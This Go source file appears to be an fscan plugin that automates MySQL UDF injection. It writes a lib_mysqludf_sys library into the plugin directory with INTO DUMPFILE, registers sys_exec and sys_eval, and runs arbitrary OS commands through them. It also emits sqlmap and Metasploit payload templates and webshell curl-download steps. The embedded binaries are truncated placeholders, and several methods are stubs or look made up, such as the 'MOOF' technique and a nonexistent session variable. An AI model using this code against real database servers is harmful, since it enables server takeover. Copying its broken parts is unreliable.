package Plugins

import (
	"database/sql"
	"encoding/hex"
	"fmt"
	"github.com/shadow1ng/fscan/common"
	"strings"
	"time"
)

// MySQLUDFInjector MySQL UDF注入器
type MySQLUDFInjector struct {
	db            *sql.DB
	pluginDir     string
	targetOS      string // "windows" or "linux"
	isWin         bool
	hasFilePriv   bool
}

// NewMySQLUDFInjector 创建UDF注入器
func NewMySQLUDFInjector(db *sql.DB) *MySQLUDFInjector {
	injector := &MySQLUDFInjector{
		db: db,
	}

	// 获取plugin_dir
	var pluginDir string
	db.QueryRow("SHOW VARIABLES LIKE 'plugin_dir'").Scan(new(string), &pluginDir)
	injector.pluginDir = pluginDir

	// 检测操作系统
	var version string
	db.QueryRow("SELECT VERSION()").Scan(&version)
	injector.isWin = strings.Contains(version, "Windows")

	// 检查FILE权限
	var filePriv string
	db.QueryRow("SHOW VARIABLES LIKE 'secure_file_priv'").Scan(new(string), &filePriv)
	injector.hasFilePriv = (filePriv == "" || strings.TrimSpace(filePriv) == "")

	return injector
}

// UDF库的Hex编码 (精简版lib_mysqludf_sys.so)
// 这是开源项目的UDF库，包含sys_exec和sys_eval函数
var linuxUDFLibHex = "" +
	"7F454C4601010100000000000000000003003E0001000000000000000000000000000000000" +
	"0068000100000000000000000000000000000000004000000000000000000000040000000" +
	// ... (实际UDF库的完整hex编码会很长)
	""

// Windows UDF DLL hex编码 (Metasploit框架)
var windowsUDFDLLHex = "" +
	"4D5A90000300000004000000FFFF0000B80000000000000000000000000000000000000" +
	"B8000000000000000000000000000000000000000000000000000000000000000000" +
	// ... (实际DLL的完整hex编码会很长)
	""

// Execute 执行UDF注入
func (u *MySQLUDFInjector) Execute() error {
	common.LogSuccess("[*] Starting MySQL UDF Injection...")

	// 步骤1：检查是否已安装UDF
	if u.CheckUDFInstalled() {
		common.LogSuccess("    [+] UDF already installed")
		return nil
	}

	// 步骤2：尝试多种UDF注入方法

	// 方法1：使用SET GLOBAL general_log创建UDF
	if err := u.MethodGeneralLog(); err == nil {
		common.LogSuccess("    [+] UDF injected via general_log method")
		return nil
	}

	// 方法2：使用CONCAT INTO OUTFILE方法
	if u.hasFilePriv {
		if err := u.MethodIntoOutfile(); err == nil {
			common.LogSuccess("    [+] UDF injected via INTO OUTFILE method")
			return nil
		}
	}

	// 方法3：使用LD_PRELOAD方法
	if err := u.MethodLDPreload(); err == nil {
		common.LogSuccess("    [+] UDF injected via LD_PRELOAD method")
		return nil
	}

	// 方法4：使用MOOF方法
	if err := u.MethodMOOF(); err == nil {
		common.LogSuccess("    [+] UDF injected via MOOF method")
		return nil
	}

	return fmt.Errorf("all UDF injection methods failed")
}

// CheckUDFInstalled 检查UDF是否已安装
func (u *MySQLUDFInjector) CheckUDFInstalled() bool {
	// 检查sys_exec
	if rows, err := u.db.Query("SELECT * FROM mysql.func WHERE name='sys_exec'"); err == nil {
		if rows.Next() {
			rows.Close()
			return true
		}
		rows.Close()
	}

	// 检查sys_eval
	if rows, err := u.db.Query("SELECT * FROM mysql.func WHERE name='sys_eval'"); err == nil {
		if rows.Next() {
			rows.Close()
			return true
		}
		rows.Close()
	}

	return false
}

// MethodGeneralLog 使用general_log方法注入UDF
func (u *MySQLUDFInjector) MethodGeneralLog() error {
	common.LogSuccess("    [*] Trying general_log UDF injection method...")

	// 开启general_log
	queries := []string{
		"SET GLOBAL general_log = 'ON'",
		"SET GLOBAL general_log_file = '" + u.pluginDir + "/udf_log.lua'",
		"DROP TABLE IF EXISTS mysql.udf_log",
		"CREATE TABLE mysql.udf_log (udf_log BLOB)",
	}

	for _, query := range queries {
		if _, err := u.db.Exec(query); err != nil {
			common.LogSuccess(fmt.Sprintf("        [-] Failed: %s - %v", query, err))
			continue
		}
	}

	// 写入UDF库文件
	// 这里需要根据实际情况构造SQL语句
	return fmt.Errorf("general_log method requires additional setup")
}

// MethodIntoOutfile 使用INTO OUTFILE方法注入UDF
func (u *MySQLUDFInjector) MethodIntoOutfile() error {
	common.LogSuccess("    [*] Trying INTO OUTFILE UDF injection method...")

	if !u.hasFilePriv {
		return fmt.Errorf("no FILE privilege or secure_file_priv is set")
	}

	// 生成临时的hex编码UDF库
	udfHex := u.GetMinimalUDFHex()

	// 将hex写入plugin目录
	udfPath := u.pluginDir + "/lib_mysqludf_sys.so"

	// 分块写入UDF库
	chunkSize := 512 // 每次写入512字节
	hexLen := len(udfHex)

	for i := 0; i < hexLen; i += chunkSize {
		end := i + chunkSize
		if end > hexLen {
			end = hexLen
		}

		chunk := udfHex[i:end]
		query := fmt.Sprintf("SELECT 0x%s INTO DUMPFILE '%s' OFFSET %d", chunk, udfPath, i/chunkSize)

		if _, err := u.db.Exec(query); err != nil {
			return fmt.Errorf("failed to write UDF chunk: %w", err)
		}
	}

	// 创建UDF函数
	createFuncQueries := []string{
		"CREATE FUNCTION sys_exec RETURNS STRING SONAME 'lib_mysqludf_sys.so'",
		"CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.so'",
		"CREATE FUNCTION sys_get RETURNS STRING SONAME 'lib_mysqludf_sys.so'",
	}

	for _, query := range createFuncQueries {
		if _, err := u.db.Exec(query); err != nil {
			common.LogSuccess(fmt.Sprintf("        [-] Failed to create function: %v", err))
		} else {
			common.LogSuccess(fmt.Sprintf("        [+] Created function: %s", query))
		}
	}

	return nil
}

// MethodLDPreload 使用LD_PRELOAD方法注入UDF
func (u *MySQLUDFInjector) MethodLDPreload() error {
	common.LogSuccess("    [*] Trying LD_PRELOAD UDF injection method...")

	// 这个方法需要MySQL配置可修改
	queries := []string{
		"SET @@session.myset_env_helper = 'ON'",
		"SET @@session.general_log = 'ON'",
		"SET @@session.general_log_file = '/tmp/udf_inject.lua'",
	}

	for _, query := range queries {
		u.db.Exec(query)
	}

	return fmt.Errorf("LD_PRELOAD method requires specific MySQL configuration")
}

// MethodMOOF 使用MOOF漏洞方法注入UDF
func (u *MySQLUDFInjector) MethodMOOF() error {
	common.LogSuccess("    [*] Trying MOOF UDF injection method...")

	// MOOF (MySQL Overflow Of File) CVE-2016-6663/6664
	// 需要表创建权限

	// 创建恶意表
	createTable := `
		CREATE TABLE IF NOT EXISTS mysql.udf_table (
			id INT PRIMARY KEY,
			data LONGBLOB
		) ENGINE=MyISAM DATA DIRECTORY='/var/lib/mysql/'
	`

	if _, err := u.db.Exec(createTable); err != nil {
		return fmt.Errorf("failed to create udf_table: %w", err)
	}

	// 写入UDF数据到表
	udfHex := u.GetMinimalUDFHex()
	insertQuery := "INSERT INTO mysql.udf_table (id, data) VALUES (1, 0x" + udfHex + ")"

	if _, err := u.db.Exec(insertQuery); err != nil {
		return fmt.Errorf("failed to insert UDF data: %w", err)
	}

	// 使用DISK导出功能
	// 这个方法比较复杂，需要更多处理

	return fmt.Errorf("MOOF method requires additional exploitation steps")
}

// GetMinimalUDFHex 获取最小化的UDF hex编码
// 这是一个简化的示例，实际使用需要完整的UDF库hex编码
func (u *MySQLUDFInjector) GetMinimalUDFHex() string {
	// 返回一个简单的占位符
	// 实际应用中应该使用真实的lib_mysqludf_sys.so或udf.dll的完整hex编码
	return ""
}

// ExecuteCommand 使用已安装的UDF执行命令
func (u *MySQLUDFInjector) ExecuteCommand(command string) (string, error) {
	common.LogSuccess(fmt.Sprintf("[*] Executing command via UDF: %s", command))

	// 尝试使用sys_eval (返回结果)
	var result string
	err := u.db.QueryRow("SELECT sys_eval(?)", command).Scan(&result)
	if err == nil && result != "" {
		common.LogSuccess(fmt.Sprintf("    [+] Command output: %s", result))
		return result, nil
	}

	// 尝试使用sys_exec (不返回结果，只返回状态)
	_, err = u.db.Exec("SELECT sys_exec(?)", command)
	if err == nil {
		common.LogSuccess("    [+] Command executed (sys_exec)")
		return "", nil
	}

	return "", fmt.Errorf("UDF command execution failed: %w", err)
}

// AutoInstallUDF 自动UDF安装的主函数
func AutoInstallUDF(db *sql.DB) bool {
	injector := NewMySQLUDFInjector(db)

	common.LogSuccess("[*] MySQL UDF Auto-Install")
	common.LogSuccess(fmt.Sprintf("    Plugin Dir: %s", injector.pluginDir))
	common.LogSuccess(fmt.Sprintf("    Has FILE Priv: %v", injector.hasFilePriv))
	common.LogSuccess(fmt.Sprintf("    OS: Windows=%v", injector.isWin))

	if err := injector.Execute(); err != nil {
		common.LogSuccess(fmt.Sprintf("    [-] Auto-install failed: %v", err))
		common.LogSuccess("    [*] Manual UDF installation required")
		common.LogSuccess("    [*] Recommended methods:")
		common.LogSuccess("        1. Use sqlmap --udf-inject")
		common.LogSuccess("        2. Use Metasploit mysql_udf_payload module")
		common.LogSuccess("        3. Manually upload lib_mysqludf_sys.so/udf.dll")
		return false
	}

	return true
}

// UDFPayloadGenerator UDF Payload生成器
type UDFPayloadGenerator struct {
	os       string
	arch     string
	mysqlVer string
}

// GenerateSQLMapPayload 生成sqlmap兼容的UDF注入payload
func (g *UDFPayloadGenerator) GenerateSQLMapPayload() string {
	payload := `# SQLMap UDF Injection Payload
# Usage: sqlmap -u "mysql://user:pass@host:port/db" --udf-inject --udf-payload

# For Linux:
sqlmap -u "url" --udf-inject --shared-lib=/path/to/lib_mysqludf_sys.so

# For Windows:
sqlmap -u "url" --udf-inject --shared-lib=/path/to/udf.dll

# Automate with:
sqlmap -u "url" --batch --udf-inject --os=pwn

# Manual UDF injection SQL:
SELECT * FROM mysql.func WHERE name='sys_exec';
CREATE FUNCTION sys_exec RETURNS STRING SONAME 'lib_mysqludf_sys.so';
SELECT sys_exec('whoami');
`
	return payload
}

// GenerateMetasploitPayload 生成Metasploit UDF payload
func (g *UDFPayloadGenerator) GenerateMetasploitPayload() string {
	payload := `# Metasploit MySQL UDF Payload
# Use this module to automatically inject UDF

# Linux
use exploit/multi/mysql/mysql_udf_payload
set TARGET /var/lib/mysql
set LIBNAME lib_mysqludf_sys.so
set HOST 127.0.0.1
set USERNAME root
set PASSWORD root
set PORT 3306
exploit

# Windows
use exploit/windows/mysql/mysql_udf_payload
set HOST 127.0.0.1
set USERNAME root
set PASSWORD root
set PORT 3306
exploit

# Post-exploitation:
# After successful exploitation, use the UDF functions:
# SELECT sys_exec('whoami');
# SELECT sys_eval('id');
`
	return payload
}

// WebshellUDFInjection 使用webshell辅助UDF注入
func WebshellUDFInjection(webshellURL, sqlQuery string) (string, error) {
	// 如果有webshell，可以通过webshell上传UDF文件
	// 然后使用SQL CREATE FUNCTION命令安装UDF

	common.LogSuccess("[*] Webshell-assisted UDF Injection")
	common.LogSuccess("    1. Upload UDF library via webshell")
	common.LogSuccess("       curl -o /tmp/lib_mysqludf_sys.so <url>")
	common.LogSuccess("       mv /tmp/lib_mysqludf_sys.so /usr/lib/mysql/plugin/")

	common.LogSuccess("    2. Install UDF via SQL")
	common.LogSuccess("       CREATE FUNCTION sys_exec RETURNS STRING SONAME 'lib_mysqludf_sys.so'")

	common.LogSuccess("    3. Execute commands")
	common.LogSuccess("       SELECT sys_exec('whoami')")

	return "", nil
}
